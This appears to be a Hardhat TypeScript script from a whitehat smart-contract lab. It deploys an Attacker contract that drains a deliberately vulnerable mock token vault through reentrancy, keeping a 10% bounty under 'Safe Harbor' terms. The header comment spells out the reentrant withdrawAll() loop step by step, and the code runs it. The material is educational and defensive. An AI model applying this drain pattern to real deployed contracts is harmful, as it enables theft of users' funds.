/// @notice Step 4 (Whitehat): Deploy Attacker and drain the vault.
///
/// The attack flow:
///   1. Register a transfer hook on MockToken so this contract gets a callback on receive
///   2. Deposit seed tokens to establish a non-zero balance in the vault
///   3. Call withdrawAll() — vault transfers tokens, triggering our hook
///   4. Inside onTokenTransfer(), call withdrawAll() again (balance still non-zero)
///   5. Repeat until the vault is empty
///   6. Split the haul per Safe Harbor terms and walk away clean
///
/// Reads:
///   - MockToken      → from ignition deployment journal
///   - VulnerableVault → from .bc_deployments.json (@cyfrin/battlechain-lib-js tracker)
///   - RECOVERY_ADDRESS → from .env (your wallet address)
///
/// Usage:
///   npm run attack

import { Contract } from "ethers";
import { network } from "hardhat";

import * as bc from "@cyfrin/battlechain-lib-js";

import AttackerModule from "../ignition/modules/Attacker.js";
import TokenArtifact from "../artifacts/src/MockToken.sol/MockToken.json" with { type: "json" };
import VaultArtifact from "../artifacts/src/VulnerableVault.sol/VulnerableVault.json" with { type: "json" };
import TokenModule from "../ignition/modules/Token.js";

const SEED_AMOUNT = 100n * 10n ** 18n; // 100 tokens
const BOUNTY_BPS = 1_000n; // 10%

const { ethers: hethers, ignition } = await network.getOrCreate();

const [signer] = await hethers.getSigners();
const chainId = Number((await hethers.provider.getNetwork()).chainId);

// VulnerableVault from @cyfrin/battlechain-lib-js tracker. Check this FIRST: if vault
// isn't tracked, setup wasn't run, and re-running ignition.deploy below would
// silently deploy a fresh (un-seeded) MockToken, leading to a confusing
// failure mid-attack.
const vault = bc.getTrackedContract("VulnerableVault", VaultArtifact.abi, signer, chainId);
if (!vault) {
  throw new Error(
    "VulnerableVault address not tracked — run `npm run setup` first.",
  );
}
const vaultAddress = await vault.getAddress();

// MockToken from ignition. ignition.deploy is idempotent: if the journal has
// a previous deployment for this chainId, it returns the existing instance.
const { token: tokenFromIgnition } = await ignition.deploy(TokenModule);
const tokenAddress = await tokenFromIgnition.getAddress();
const token = new Contract(tokenAddress, TokenArtifact.abi, signer);

const recoveryAddress = process.env["RECOVERY_ADDRESS"];
if (!recoveryAddress) {
  throw new Error("RECOVERY_ADDRESS not set in .env");
}

const vaultBefore: bigint = await token["balanceOf"](vaultAddress);
console.log(`Vault balance before: ${Number(vaultBefore / 10n ** 18n)} tokens`);

// Deploy Attacker via ignition (vanilla deploy)
console.log("Deploying attacker...");
const { attacker } = await ignition.deploy(AttackerModule, {
  parameters: {
    Attacker: {
      vault: vaultAddress,
      token: tokenAddress,
      recoveryAddress,
      bountyBps: BOUNTY_BPS,
    },
  },
});
const attackerAddress = await attacker.getAddress();
console.log(`Attacker deployed: ${attackerAddress}`);

// Execute the attack
await (await attacker["attack"](SEED_AMOUNT)).wait();

// Tally
const vaultAfter: bigint = await token["balanceOf"](vaultAddress);
const bounty: bigint = await token["balanceOf"](signer.address);
const returned: bigint = await token["balanceOf"](recoveryAddress);

console.log("\n--- Vault drained ---");
console.log(`Vault before:         ${Number(vaultBefore / 10n ** 18n)} tokens`);
console.log(`Vault after:          ${Number(vaultAfter / 10n ** 18n)} tokens`);
console.log(`Bounty kept:          ${Number(bounty / 10n ** 18n)} tokens`);
console.log(`Returned to protocol: ${Number(returned / 10n ** 18n)} tokens`);
